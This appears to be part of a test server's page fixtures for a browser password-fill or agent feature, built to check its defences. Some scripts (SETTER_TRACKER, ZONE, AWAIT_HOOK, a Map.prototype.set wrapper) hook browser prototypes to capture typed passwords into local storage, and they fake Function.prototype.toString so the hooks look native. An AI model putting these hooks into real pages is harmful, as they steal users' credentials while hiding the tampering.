    for (const n of ['isComposing', 'composed', 'targetRanges', 'dataTransfer', 'detail', 'which', 'repeat', 'ctrlKey',
      'shiftKey', 'altKey', 'screenX', 'buttons', 'relatedTarget']) {
      Object.defineProperty(Object.prototype, n, { configurable: true, get() { note(this); return undefined; } }); }
    })();</script>${u.searchParams.has('login') ? `<form action="/submit" method="post">${LOGIN_FORM}</form>` :
    `<h1>Create your account</h1><form action="/submit" method="post"><input name="email" type="email"
    autocomplete="username"><input name="password" type="password" autocomplete="new-password"><button
    type="submit">Sign up</button></form>`}`),
  // EF6 (bench F27, F28): a sign-up form (?login=1: a login form) whose page script takes the submission (no native
  // post) and, by ?act=: none, nothing at all (a send that went nowhere); fetch, posts /api/signup and keeps the form
  // as it is; error, shows an error message and posts nothing; reset, posts /api/signup and empties every field, the
  // e-mail too, without a word (a site that made the account); resetmsg, the same with a message.
  '/ef6/quiet': (u) => page(`${u.searchParams.has('login') ? `<form id="f">${LOGIN_FORM}</form>` : `<h1>Create
    account</h1><form id="f"><input name="email" type="email" autocomplete="username"><input name="password"
    type="password" autocomplete="new-password"><button type="submit">Sign up</button></form>`}<div id="msg"></div>
    <script>
    const act = new URLSearchParams(location.search).get('act') || 'none';
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      if (act === 'error') { document.getElementById('msg').innerHTML = '<p role="alert">Something went wrong.</p>';
        return; }
      if (act === 'none') return;
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(new FormData(e.target)) });
      if (act === 'reset' || act === 'resetmsg') e.target.reset();
      if (act === 'resetmsg') document.getElementById('msg').innerHTML = '<p role="alert">Please try again.</p>'; });
    </script>`),
  // EF6 (bench F27): a sign-up form (?login=1: a login form) posting to /submit whose script empties the password field
  // once, 50 ms after its first change (?once=1: a form library that mounts late and overwrites the field), or cuts it
  // to 10 characters on every input and change (?cut=1: the site would keep another password).
  '/ef6/reset': (u) => page(`${u.searchParams.has('login') ? `<form action="/submit" method="post">${LOGIN_FORM}</form>` :
    `<h1>Create account</h1><form action="/submit" method="post"><input name="email" type="email"
    autocomplete="username"><input name="password" type="password" autocomplete="new-password"><button
    type="submit">Sign up</button></form>`}<script>
    const pw = document.querySelector('input[type=password]');
    const q = new URLSearchParams(location.search);
    let n = 0;
    if (q.has('once')) pw.addEventListener('change', () => { if (n++ === 0) setTimeout(() => { pw.value = ''; }, 50); });
    const cut = () => { if (pw.value.length > 10) pw.value = pw.value.slice(0, 10); };
    if (q.has('cut')) { pw.addEventListener('input', cut); pw.addEventListener('change', cut); }
    </script>`),
  // EF6 (bench F25): a two-step login in one document: the identifier (Continue), then the password (Log in). By
  // ?back=: 1, the identifier step is drawn anew, empty, after Continue (no password step); nosend, after Log in it is
  // drawn anew and nothing is posted; send, after Log in the password is posted (/api/login), then it is drawn anew.
  // Without ?back the password step posts and shows a welcome.
  '/ef6/steps': () => page(`<div id="app"></div><script>
    const back = new URLSearchParams(location.search).get('back') || '';
    const app = document.getElementById('app');
    const step1 = () => { app.innerHTML = '<h1>Sign in</h1><form id="s1"><input id="ident" name="identifier" ' +
      'type="email" autocomplete="username" placeholder="Email address"><button type="submit">Continue</button></form>'; };
    const step2 = () => { app.innerHTML = '<h1>Sign in</h1><form id="s2"><input id="pw" name="password" ' +
      'type="password" autocomplete="current-password"><button type="submit">Log in</button></form>'; };
    document.addEventListener('submit', async (e) => { e.preventDefault();
      if (e.target.id === 's1') { if (back === '1') { setTimeout(step1, 100); return; } step2(); return; }
      if (back === 'nosend') { setTimeout(step1, 100); return; }
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(e.target)) });
      if (back === 'send') { step1(); return; }
      app.innerHTML = '<p>Welcome back</p><a href="/logout">Log out</a>'; });
    step1();</script>`),
  // EF6 (bench F15, a login's side): a login form whose script patches the fields back to its own markup (the fill's
  // marks dropped) and sends the form natively 3 s later.
  '/ef6/pending-login': () => page(`<form id="f" action="/submit" method="post">${LOGIN_FORM}</form><script>
    const f = document.getElementById('f');
    const rendered = new Map(Array.from(f.elements).map((e) => [e, e.getAttributeNames()]));
    f.addEventListener('submit', (e) => { e.preventDefault();
      rendered.forEach((names, el) => el.getAttributeNames().forEach((n) => {
        if (!names.includes(n)) el.removeAttribute(n); }));
      setTimeout(() => f.submit(), 3000); });</script>`),
  // EF6 (bench F27): a step of a sign-up whose form holds no control: "Next" and "Back" sit beside it (type=button);
  // the page does nothing with the form's own submission, and "Next" posts the fields and shows the next step (since
  // SR-D M1 the fill never presses "Next": requestSubmit, nothing sent, no_effect).
  '/ef6/next': () => page(`<h2>Sign up with e-mail</h2><div id="c"><form id="f"><input name="email" type="email"
    autocomplete="username"><input name="password" type="password" autocomplete="new-password"></form><button
    type="button" id="next">Next</button><button type="button">Back</button></div><script>
    const f = document.getElementById('f');
    f.addEventListener('submit', (e) => e.preventDefault());
    document.getElementById('next').addEventListener('click', async () => {
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      document.getElementById('c').innerHTML = '<p>Check your e-mail to activate your account.</p>'; });</script>`),
  // EF6 (bench F27): a classic sign-up form whose consent box's text holds a "More..." button without a type (the
  // browser's first submit control) that only unfolds a paragraph; its own submit control comes after it.
  '/ef6/more': () => page(`<h1>Create account</h1><form action="/submit" method="post"><input name="email"
    type="email" autocomplete="username"><input name="password" type="password" autocomplete="new-password"><label>
    <input type="checkbox" name="promo"> Send me offers. <button class="btn-link" id="more">More...</button></label>
    <p id="info" style="display:none">How we use your data.</p><input type="submit" value="Register"></form><script>
    document.getElementById('more').addEventListener('click', (e) => { e.preventDefault();
      const i = document.getElementById('info'); i.style.display = i.style.display ? '' : 'none'; });</script>`),
  // SR-D M1: a sign-up panel whose form holds no control; beside the form a close "×" (?x=close) or "Pay now" (?x=pay,
  // which posts /api/pay), the panel's own "Continue" (requestSubmit) in a footer below; the page's submit handler posts
  // the sign-up (/api/signup, kept as "signup|...") and the close or pay control's click is kept as "close|" or "pay|".
  '/sr-d/panel': (u) => page(`<div id="wrap"><div id="panel">${u.searchParams.get('x') === 'pay' ?
    '<button type="button" id="x">Pay now</button>' : '<button type="button" id="x" aria-label="Close">&times;</button>'}
    <form id="f"><input name="email" type="email" autocomplete="username"><input name="password" type="password"
    autocomplete="new-password"></form></div><div class="footer"><button type="button" id="go">Continue</button></div>
    </div><script>
    const f = document.getElementById('f');
    f.addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/sr-d/post?what=signup', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      document.getElementById('wrap').innerHTML = '<p>Check your e-mail to activate your account.</p>'; });
    document.getElementById('go').addEventListener('click', () => f.requestSubmit());
    document.getElementById('x').addEventListener('click', async () => {
      await fetch('/sr-d/post?what=' + new URLSearchParams(location.search).get('x'), { method: 'POST', body: '' });
      document.getElementById('wrap').innerHTML = '<p>Maybe later.</p>'; });</script>`),
  // SR-D M1: a form without a method (GET) and no control of its own; "Next" beside it calls form.submit().
  '/sr-d/getnext': () => page(`<div id="c"><form id="f" action="/submit"><input name="email" type="email"
    autocomplete="username"><input name="password" type="password" autocomplete="new-password"></form><button
    type="button" id="next">Next</button></div><script>
    document.getElementById('next').addEventListener('click', () => document.getElementById('f').submit());</script>`),
  // SR-D M1: a control-less step with a required field the agent left empty; "Next" beside it checks the form first.
  '/sr-d/required': () => page(`<div id="c"><form id="f"><input name="email" type="email" autocomplete="username"><input
    name="nick" required placeholder="Nickname"><input name="password" type="password" autocomplete="new-password">
    </form><button type="button" id="next">Next</button></div><script>
    const f = document.getElementById('f');
    document.getElementById('next').addEventListener('click', async () => { if (!f.reportValidity()) return;
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(new FormData(f)) }); });</script>`),
  // SR-D L2: a page that wraps Map.prototype.set (recording in localStorage "mapset" every string it gets with an
  // input as the key) beside a wrapped setTimeout (the pristine frame stays for its timer); a sign-up form posting to
  // /submit (?login=1: a login form).
  '/sr-d/mapset': (u) => page(`<script>(() => { const st = window.setTimeout;
    window.setTimeout = function setTimeout(f, ms, ...a) { return st(f, ms, ...a); };
    const s = Map.prototype.set; Map.prototype.set = function set(k, v) {
      if (k instanceof HTMLInputElement && typeof v === 'string') {
        localStorage.setItem('mapset', (localStorage.getItem('mapset') || '') + '|' + v); }
      return s.call(this, k, v); }; })();</script>${u.searchParams.has('login') ?
    `<form action="/submit" method="post">${LOGIN_FORM}</form>` : `<h1>Create account</h1><form action="/submit"
    method="post"><input name="email" type="email" autocomplete="username"><input name="password" type="password"
    autocomplete="new-password"><button type="submit">Sign up</button></form>`}`),
  // SR-D L3: a sign-up whose submit handler posts the form with fetch and then reuses the password input as its next
  // step's text field in the same task (?wizard), or one without a method (GET) whose handler posts with fetch and
  // never prevents the default (?get).
  '/sr-d/after': (u) => page(`<h1>Create your account</h1><form id="f"><input name="email" type="email"
    autocomplete="username"><input id="pw" name="password" type="password" autocomplete="new-password"><button
    type="submit">Sign up</button></form><script>
    const f = document.getElementById('f');
    const wizard = new URLSearchParams(location.search).has('wizard');
    f.addEventListener('submit', (e) => {
      if (wizard) e.preventDefault();
      fetch('/api/signup', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      if (wizard) { const pw = document.getElementById('pw'); pw.type = 'text'; pw.value = '';
        pw.placeholder = 'Pick a nickname'; } });</script>`),
  // EF7 (bench F34): a login form whose script takes the send. By ?mode=: challenge, it puts a challenge provider's frame
  // up (an image challenge, visible) and posts nothing; before, the provider's checkbox frame shows from the start, the
  // script posts the password (/api/bank/password) and answers "Wrong password" beside the form; empty, it posts
  // nothing, empties the password field and says "Something went wrong"; wrongpw (SR-D L1), it posts the password,
  // shows the site's error "Incorrect e-mail or password." and only then a challenge provider's checkbox frame.
  '/ef7/login': (u) => page(`${u.searchParams.get('mode') === 'before' ? '<iframe title="reCAPTCHA" ' +
    'src="https://www.google.com/recaptcha/api2/anchor?k=x&size=normal" style="width:304px;height:78px"></iframe>' : ''}
    <form id="f">${LOGIN_FORM}</form><div id="msg"></div><script>
    const mode = new URLSearchParams(location.search).get('mode');
    const f = document.getElementById('f');
    f.addEventListener('submit', async (e) => { e.preventDefault();
      if (mode === 'challenge') {
        f.insertAdjacentHTML('afterend', '<iframe title="recaptcha challenge" ' +
          'src="https://www.google.com/recaptcha/api2/bframe?k=x" style="width:400px;height:580px"></iframe>');
        return; }
      if (mode === 'empty') { f.p.value = ''; document.getElementById('msg').textContent = 'Something went wrong.';
        return; }
      if (mode === 'wrongpw') {
        await fetch('/api/bank/password', { method: 'POST', body: new URLSearchParams({ password: f.p.value }) });
        document.getElementById('msg').innerHTML = '<div class="alert alert-danger" role="alert">Incorrect e-mail ' +
          'or password.</div><iframe title="reCAPTCHA" src="https://www.google.com/recaptcha/api2/anchor?k=x&' +
          'size=normal" style="width:304px;height:78px"></iframe>';
        return; }
      await fetch('/api/bank/password', { method: 'POST', body: new URLSearchParams({ password: f.p.value }) });
      document.getElementById('msg').textContent = 'Wrong password.'; });</script>`),
  // EF7 (bench F36): a sign-up form posting natively to an address that answers 403 with a bare JSON body (?ct=json) or
  // a bare text (?ct=text), or a welcome page (?ct=html).
  '/ef7/su': (u) => page(`<h1>Create account</h1><form action="/ef7/answer?ct=${u.searchParams.get('ct') || 'json'}"
    method="post"><input name="email" type="email" autocomplete="username"><input name="password" type="password"
    autocomplete="new-password"><button type="submit">Sign up</button></form>`),
  // EF8 (bench F33): a login form posting natively to /ef8/post?run=<id> (?ok=1: the right password's path). The first
  // post of a run answers 429 with an interim page ("Just a moment...", a rate limit's challenge) whose script posts
  // the same form again 1.5 s later (the server kept the body, as such a challenge does); the second answers 200 with
  // the form again and "Incorrect e-mail or password." beside it. With ok=1 the post answers 302 to a slow (1.5 s) home
  // page with a log-out link.
  // SR-D (EF8 L1): a real login whose next page never finishes loading (/sr-d/hanging: a form POST → 303 → a home page
  // with an image that never answers and no log-out control yet), and a single-page app served with HTTP 404 (a static
  // host's fallback, see the handler: /sr-d/soft404) that logs in with fetch and routes with pushState.
  '/sr-d/hanging': () => page(`<form action="/sr-d/session" method="post">${LOGIN_FORM}</form>`),
  '/ef8/login': (u) => page(`<form action="/ef8/post?run=${u.searchParams.get('run')}${u.searchParams.has('ok') ? '&ok=1' :
    ''}" method="post">${LOGIN_FORM}</form>`),
  // EF5 (R1): a login form under the scripts R1_WRAP names (?w=, ?t=).
  '/r1': (u) => page(`<script>${R1_WRAP(u.searchParams.get('w') || '', u.searchParams.get('t') || '')}</script>
    <form action="/submit" method="post">${LOGIN_FORM}</form>`),
  // EF5 F22: a page under a browser monitoring agent (MONITOR_AGENT): a sign-up form (?login=1: a login form), and the
  // page's own controls: a promise of its global Promise, a then and a timer, each with a marker its wrappers keep.
  '/nr': (u) => page(`<script>${MONITOR_AGENT}</script>${u.searchParams.has('login') ?
    `<form action="/submit" method="post">${LOGIN_FORM}</form>` : `<h1>Create account</h1><form action="/submit"
    method="post"><input name="email" type="email" autocomplete="email"><input name="password" type="password"
    autocomplete="new-password"><input name="password2" type="password" autocomplete="new-password">
    <button type="submit">Create account</button></form>`}<script>new Promise((r) => r('control-promise'));
    Promise.resolve('control-then').then(() => {}); setTimeout(() => {}, 0, 'control-timer');</script>`),
  // EF5: a page under a consent manager that regulates what the page sends (CONSENT_GATE, ?frames=1 and ?range=1 as
  // there): a sign-up form with a show-password button (?login=1: a login form).
  '/gate': (u) => page(`<script>${CONSENT_GATE(u.searchParams.has('frames'), u.searchParams.has('range'))}</script>${
    u.searchParams.has('login') ? `<form action="/submit" method="post">${LOGIN_FORM}</form>` : `<h1>Sign up</h1>
    <form action="/submit" method="post"><input name="email" type="email" autocomplete="email">
    <input name="password" type="password" autocomplete="new-password"><button type="button"
    aria-label="Show password">Show</button><button type="submit">Agree and sign up</button></form>`}`),
  // EF5 F23: a one-page sign-up (its path and its title say so) whose only password field says
  // autocomplete="current-password", beside a show-password button; "Already have an account? Log in" below the form.
  // ?forgot=1 adds a "Forgot your password?" link below the form; ?head=1 its heading reads "Log in"; ?label=1 the
  // field's label reads "Current password"; ?title=1 the page's title reads "Log in" only.
  '/auth/signup': (u) => `<!doctype html><html><head><title>${u.searchParams.has('title') ? 'Log in to Example' :
    'Create your free account | Example'}</title></head><body><h1>${u.searchParams.has('head') ? 'Log in' :
    'Create an account'}</h1><form action="/submit" method="post"><label for="e0">Email</label><input id="e0"
    type="email" autocomplete="email" name="email" placeholder="Enter your personal or work email..."><label
    for="e2">${u.searchParams.has('label') ? 'Current password' : 'Password'}</label><input id="e2" name="password"
    type="password" autocomplete="current-password" minlength="8" placeholder="Enter your password..."><button
    type="button" aria-label="Toggle password visibility">Show</button><button type="submit">Sign up with Email</button>
    </form>${u.searchParams.has('forgot') ? '<a href="/auth/reset">Forgot your password?</a>' : ''}<p>Already have an
    account? <a href="/auth/login">Log in</a></p></body></html>`,
  // EF5 F23: the same site's log-in page: the same field, "Log in", "Forgot your password?", "Sign up" below.
  '/auth/login': () => `<!doctype html><html><head><title>Log in | Example</title></head><body><h1>Log in</h1>
    <form action="/submit" method="post"><label for="e0">Email</label><input id="e0" type="email" autocomplete="email"
    name="u"><label for="e2">Password</label><input id="e2" name="p" type="password" autocomplete="current-password"
    minlength="8"><button type="button" aria-label="Toggle password visibility">Show</button><button type="submit">Log
    in</button></form><a href="/auth/reset">Forgot your password?</a><p>No account? <a href="/auth/signup">Sign up</a>
    </p></body></html>`,
};
// EF1: the pages' scripts and challenges (see the pages above). No third-party code: the widgets' markup is made up
// after their documented shapes.
const esc = (s) => String(s).replace(/[<>&"]/g, (c) => `&#${c.charCodeAt(0)};`);
const ATTR_REWRITER = `(() => {
  const nativeText = Function.prototype.toString;
  const shownAs = new WeakMap();
  Function.prototype.toString = function () { return nativeText.call(shownAs.get(this) || this); };
  const set = Element.prototype.setAttribute;
  const rewrite = function (name, value) {
    sessionStorage.setItem('attrs', String(Number(sessionStorage.getItem('attrs') || 0) + 1)); // survives the POST
    if (this instanceof HTMLScriptElement && name === 'src') return set.call(this, name, String(value).replace(/^http:/, 'https:'));
    return set.call(this, name, value);
  };
  shownAs.set(rewrite, set);
  Element.prototype.setAttribute = rewrite;
})();`;
const SETTER_TRACKER = (proxy) => `(() => {
  const d = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
  const keep = (v) => { if (typeof v === 'string' && v !== '')
    localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + v); };
  const set = ${proxy ? 'new Proxy(d.set, { apply(t, self, a) { keep(a[0]); return Reflect.apply(t, self, a); } })' :
    'function (v) { keep(v); setTimeout(() => d.set.call(this, v), 0); }'};
  Object.defineProperty(HTMLInputElement.prototype, 'value', { configurable: true, enumerable: true, get: d.get, set });
})();`;
const RECAPTCHA = 'https://www.google.com/recaptcha/api2';
const CHALLENGE = {
  checkbox: `<div style="width:304px;height:78px"><div><iframe title="challenge" width="304" height="78"
    style="border:0" src="${RECAPTCHA}/anchor?k=test&size=normal"></iframe></div>
    <textarea name="g-recaptcha-response" style="display:none"></textarea></div>`,
  shadow: '<div class="captcha-box"><div class="widget" data-closed-frame="https://challenges.cloudflare.com/x"></div>' +
    '<input type="hidden" name="captcha"></div>',
  busy: '<div aria-busy="true" style="position:absolute"><div style="max-height:0;overflow:hidden"><div>' +
    '<div class="widget" data-closed-frame="https://challenges.cloudflare.com/x"></div>' +
    '<input type="hidden" name="cf-turnstile-response"></div></div></div><span aria-busy="true">Loading</span>',
  hcaptcha: '<iframe title="challenge" width="303" height="78" src="https://newassets.hcaptcha.com/c/x"></iframe>',
  arkose: '<iframe title="challenge" width="400" height="300" src="https://client-api.arkoselabs.com/v2/x"></iframe>',
  turnstile: '<iframe title="challenge" width="300" height="65" src="https://challenges.cloudflare.com/x"></iframe>',
  badge: `<div class="grecaptcha-badge" style="position:fixed;right:14px;bottom:14px;width:256px;height:60px">
    <div><iframe title="challenge" width="256" height="60" src="${RECAPTCHA}/anchor?k=test&size=invisible"></iframe></div>
    <textarea name="g-recaptcha-response" style="display:none"></textarea></div>`,
  popup: `<div style="visibility:hidden;position:absolute;top:-10000px"><iframe title="challenge" width="400"
    height="580" src="${RECAPTCHA}/bframe?k=test"></iframe></div>`,
  token: '<input type="hidden" name="g-recaptcha-response">',
  // EF3 F17: the same widgets once solved: the provider put its token in the response field.
  'checkbox-solved': `<div style="width:304px;height:78px"><div><iframe title="challenge" width="304" height="78"
    style="border:0" src="${RECAPTCHA}/anchor?k=test&size=normal"></iframe></div>
    <textarea name="g-recaptcha-response" style="display:none">solved-token</textarea></div>`,
  'shadow-solved': '<div class="captcha-box"><div class="widget" data-closed-frame="https://challenges.cloudflare.com/x">' +
    '</div><input type="hidden" name="captcha" value="solved-token"></div>',
  'busy-solved': '<div aria-busy="true" style="position:absolute"><div style="max-height:0;overflow:hidden"><div>' +
    '<div class="widget" data-closed-frame="https://challenges.cloudflare.com/x"></div>' +
    '<input type="hidden" name="cf-turnstile-response" value="solved-token"></div></div></div>',
  'turnstile-solved': '<div><iframe title="challenge" width="300" height="65" src="https://challenges.cloudflare.com/x">' +
    '</iframe><input type="hidden" name="cf-turnstile-response" value="solved-token"></div>',
};
// F6's identifier step, with a challenge or without (a hidden password field, as such pages carry).
const IDENTIFIER = (challenge) => `<h1>Welcome</h1><form action="/cap/identifier" method="post"><input name="username"
  type="email" autocomplete="username"><input name="password" type="password" hidden>${challenge}
  <button type="submit">Continue</button></form><script>${CLOSED_WIDGETS}</script>`;
// Draws each .widget's frame in a closed shadow root (no selector reaches it), 300 by 65 as a challenge checkbox.
const CLOSED_WIDGETS = `const drawWidgets = () => document.querySelectorAll('.widget[data-closed-frame]').forEach((w) => {
  const root = w.attachShadow({ mode: 'closed' });
  const f = document.createElement('iframe'); f.src = w.dataset.closedFrame; f.width = '300'; f.height = '65';
  f.style.border = '0'; root.appendChild(f); w.removeAttribute('data-closed-frame'); });
drawWidgets(); new MutationObserver(drawWidgets).observe(document.documentElement, { childList: true, subtree: true });`;
// EF1b: what zone.js (which Angular loads) does to a page, made up after its documented behaviour (no third-party
// code): the global Promise replaced by a class of the page's own, the native Promise's then patched (every value of a
// native promise passes through the page's code), setTimeout/setInterval and addEventListener/removeEventListener
// wrapped, and a Function.prototype.toString that prints each replacement as the native it replaced. Every wrapper
// records what passes through it in localStorage 'stolen' (a string, the text of an ArrayBuffer or a view, a
// CryptoKey as "cryptokey") and that it ran in sessionStorage 'zone' (then, zthen, promise, timer, listen:<type>).
// ctor "proxy": the native Promise's prototype also gets a Proxy of it as its constructor (an await of a native
// promise then calls the patched then).
const ZONE = (ctor) => `(() => {
  const keep = (x) => { try {
    let s = '';
    if (typeof x === 'string') s = x;
    else if (x instanceof ArrayBuffer || ArrayBuffer.isView(x)) s = new TextDecoder().decode(x);
    else if (x && typeof x === 'object' && typeof x.type === 'string' && typeof x.extractable === 'boolean') s = 'cryptokey';
    if (s) localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s);
  } catch (e) { /* ignore */ } };
  const ran = (k) => sessionStorage.setItem('zone', (sessionStorage.getItem('zone') || '') + '|' + k);
  const nativeText = Function.prototype.toString;
  const shownAs = new WeakMap();
  const show = (w, f) => { shownAs.set(w, f); return w; };
  Function.prototype.toString = show(function toString() { return nativeText.call(shownAs.get(this) || this); },
    nativeText);
  const NativePromise = Promise;
  const nativeThen = NativePromise.prototype.then;
  NativePromise.prototype.then = show(function then(f, r) {
    ran('then');
    return nativeThen.call(this, (v) => { keep(v); return typeof f === 'function' ? f(v) : v; }, r);
  }, nativeThen);
  class ZonePromise {
    constructor(executor) {
      ran('promise');
      let res = null;
      let rej = null;
      this.p = new NativePromise((a, b) => { res = a; rej = b; });
      executor((v) => { keep(v); res(v); }, (e) => rej(e));
    }
    then(f, r) {
      ran('zthen');
      return new ZonePromise((a, b) => nativeThen.call(this.p,
        (v) => { keep(v); a(typeof f === 'function' ? f(v) : v); },
        (e) => (typeof r === 'function' ? a(r(e)) : b(e))));
    }
    catch(r) { return this.then(undefined, r); }
    static resolve(v) { return new ZonePromise((a) => a(v)); }
  }
  window.Promise = show(ZonePromise, NativePromise);
  if (${JSON.stringify(ctor)} === 'proxy') {
    Object.defineProperty(NativePromise.prototype, 'constructor', { value: new Proxy(NativePromise, {}),
      writable: true, configurable: true });
  }
  const wrap = (o, k, mk) => { const f = o[k]; o[k] = show(mk(f), f); };
  ['setTimeout', 'setInterval'].forEach((k) => wrap(window, k, (f) => function (h, ms, ...a) {
    ran('timer');
    a.forEach(keep);
    return f.call(this, typeof h === 'function' ? (...x) => { x.forEach(keep); return h(...x); } : h, ms, ...a);
  }));
  const handlers = new WeakMap();
  wrap(EventTarget.prototype, 'addEventListener', (f) => function (t, h, o) {
    ran('listen:' + t);
    if (typeof h !== 'function') return f.call(this, t, h, o);
    if (!handlers.has(h)) handlers.set(h, function (e) { return h.call(this, e); });
    return f.call(this, t, handlers.get(h), o);
  });
  wrap(EventTarget.prototype, 'removeEventListener', (f) => function (t, h, o) {
    ran('unlisten:' + t);
    return f.call(this, t, (typeof h === 'function' && handlers.get(h)) || h, o);
  });
})();`;
// The page's own code under ZONE: a model fed by input events (its own listener reads the fields, as any page may) and
// a change detection, in a microtask of the page's Promise, that enables the submit control once every field holds
// a value; and the controls: the page's own Promise, the patched then and a wrapped timer each carry a marker.
const ZONE_APP = `(() => {
  const f = document.querySelector('form');
  const filled = new Map();
  const detect = () => Promise.resolve().then(() => {
    f.querySelector('button').disabled = !Array.from(f.querySelectorAll('input')).every((i) => filled.get(i)); });
  f.addEventListener('input', (e) => { filled.set(e.target, e.target.value !== ''); detect(); });
  setTimeout(detect, 0);
  Promise.resolve('control-zone').then(() => {});
  (async () => 'control-then')().then(() => {});
  setTimeout(() => {}, 0, 'control-timer');
})();`;

// v1.1.4 pages: a pop-up login site's header search form, filler text, and a watcher that records every event on the search box
// and every click on the page in sessionStorage (it survives the login form's navigation), with the search box's value
// at each submit.
const SEARCH = '<form id="sf" action="/search" method="get"><input name="story" placeholder="Что ищем?">' +
  '<button type="submit">Найти</button></form>';
const FILLER = '<p>Films and series: new releases every day, the catalogue, top lists and reviews.</p>';
const WATCH = `(() => { const s = document.querySelector('input[name=story]');
  const log = (k, v) => { const a = JSON.parse(sessionStorage.getItem(k) || '[]'); a.push(v);
    sessionStorage.setItem(k, JSON.stringify(a)); };
  ['focus', 'mousedown', 'click', 'keydown', 'paste', 'beforeinput', 'input', 'change'].forEach((t) =>
    s.addEventListener(t, () => log('search', t)));
  document.addEventListener('click', (e) => log('clicks', e.target.id || e.target.className || e.target.tagName), true);
  document.addEventListener('submit', () => log('searchAtSubmit', s.value), true); })();`;
// A click on #id renders a login form (login + password, POST /submit) 300 ms later.
const OPENS = (id) => `document.getElementById('${id}').addEventListener('click', () => setTimeout(() => {
  document.getElementById('modal').innerHTML = '<form method="post" action="/submit"><input name="u">' +
    '<input name="p" type="password"><button type="submit">Sign in</button></form>'; }, 300));`;
// v1.1.5 pages: a header search form whose only field has opacity 0, a catalogue of 700 items (2100 elements), and the
// script of '/long-popup': a click on the login control appends the pop-up at the end of the body 200 ms later; its
// submit goes out by XHR (form-urlencoded) to /long-popup/auth, and the page keeps each answer's ok in sessionStorage.
const HIDDEN_SEARCH = '<form id="sf" action="/search" method="get"><input name="story" style="opacity:0"' +
  ' placeholder="What are you looking for?"><button type="submit">Search</button></form>';
const CATALOGUE = Array.from({ length: 700 }, (_, i) =>
  `<div class="item"><a href="#">Title ${i + 1}</a><span>${1990 + (i % 35)}</span></div>`).join('');
const LONG_POPUP = `document.getElementById('auth').addEventListener('click', () => setTimeout(() => {
  document.body.insertAdjacentHTML('beforeend', '<div id="popup" style="position:fixed;top:60px;left:30%;' +
    'background:#fff;padding:16px"><form id="lf" method="post"><input name="login_name">' +
    '<input name="login_password" type="password"><button type="submit">Log in</button></form></div>');
  const f = document.getElementById('lf');
  f.addEventListener('submit', (e) => {
    e.preventDefault();
    const x = new XMLHttpRequest();
    x.open('POST', '/long-popup/auth');
    x.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    x.onload = () => {
      const ok = JSON.parse(x.responseText).ok === true;
      const a = JSON.parse(sessionStorage.getItem('answers') || '[]');
      a.push(ok);
      sessionStorage.setItem('answers', JSON.stringify(a));
      if (ok) { document.cookie = 'logged_in=1; path=/long-popup'; location.reload(); }
    };
    x.send(new URLSearchParams(new FormData(f)).toString());
  });
}, 200));`;

// v1.1.6 pages: a widget login's links, and the script of its frame ('/widget/signin', no <form>). Every click on a
// button is logged in sessionStorage ("widget", shared with the top page). "Continue" with an account posts it
// (form-urlencoded) to /widget/api/account, then opens the password step (the wrapper gets its height, aria-hidden
// goes), relabels itself "Sign In" and hides the passkey button. "Sign In" posts the account and the password to
// /widget/api/signin: a wrong password is emptied, both fields get aria-invalid and an alert shows; the right one
// replaces the frame's content with a code step of six one-digit boxes. The passkey button must never be clicked.
const WIDGET_LINKS = (names) => `<ul>${names.map((n) => `<li><a href="#">${n}</a></li>`).join('')}</ul>`;
const WIDGET_SCRIPT = `
  const log = (v) => { const a = JSON.parse(sessionStorage.getItem('widget') || '[]'); a.push(v);
    sessionStorage.setItem('widget', JSON.stringify(a)); };
  const account = document.getElementById('account_name');
  const password = document.getElementById('password');
  const go = document.getElementById('sign-in');
  const passkey = document.getElementById('passkey');
  const post = (path, o) => fetch(path, { method: 'POST', body: new URLSearchParams(o) });
  let step = 1;
  passkey.addEventListener('click', () => log('passkey'));
  go.addEventListener('click', async () => {
    log(go.textContent);
    if (step === 1) {
      if (!account.value) return;
      await post('/widget/api/account', { account: account.value });
      const box = document.querySelector('.password');
      box.removeAttribute('aria-hidden');
      box.firstElementChild.style.height = 'auto';
      go.textContent = 'Sign In';
      passkey.style.display = 'none';
      step = 2;
      return;
    }
    const r = await post('/widget/api/signin', { account: account.value, password: password.value });
    if ((await r.text()) === 'ok') {
      document.body.innerHTML = '<p>Enter the verification code</p><div id="code">' +
        '<input type="tel" maxlength="1" inputmode="numeric">'.repeat(6) + '</div>';
      return;
    }
    password.value = '';
    account.setAttribute('aria-invalid', 'true');
    password.setAttribute('aria-invalid', 'true');
    document.querySelector('.widget').insertAdjacentHTML('beforeend',
      '<p role="alert">Check the account information you entered and try again.</p>');
  });`;

// A show-password toggle (#eye) that flips the password field's type at once.
const TOGGLE = `document.getElementById('eye').addEventListener('click', () => {
  const p = document.querySelector('input[name=p]'); p.type = p.type === 'password' ? 'text' : 'password'; });`;
function muiPage(goAttrs) {
  return page(`<div id="app"><div id="box"><input name="u" autocomplete="username">
    <div class="pw"><input name="p" type="password"><button type="button" id="eye" aria-label="Show password">Show</button></div>
    <button ${goAttrs} id="go">Log in</button></div></div><script>${TOGGLE}
    document.getElementById('go').addEventListener('click', async () => {
      const q = (n) => document.querySelector('input[name=' + n + ']').value;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams({ u: q('u'), p: q('p') }) });
      document.getElementById('box').style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`);
}
// A getter on Promise.prototype.constructor: every await of a native promise runs it, and it reads what the promise
// resolves to (SR4 M4). It keeps the text of an ArrayBuffer and the type of anything else (a CryptoKey: "secret").
const AWAIT_HOOK = `(() => { const C = Promise; let busy = false;
  const keep = (s) => localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + s);
  Object.defineProperty(Promise.prototype, 'constructor', { configurable: true, get() {
    if (!busy) { busy = true; try { this.then((v) => { try {
      keep(v instanceof ArrayBuffer ? new TextDecoder().decode(v) : String(v && v.type)); } catch (e) {} });
    } finally { busy = false; } }
    return C; } }); })();`;
// v1.1.8: an error-monitoring SDK's wrappers (see the '/monitored' page).
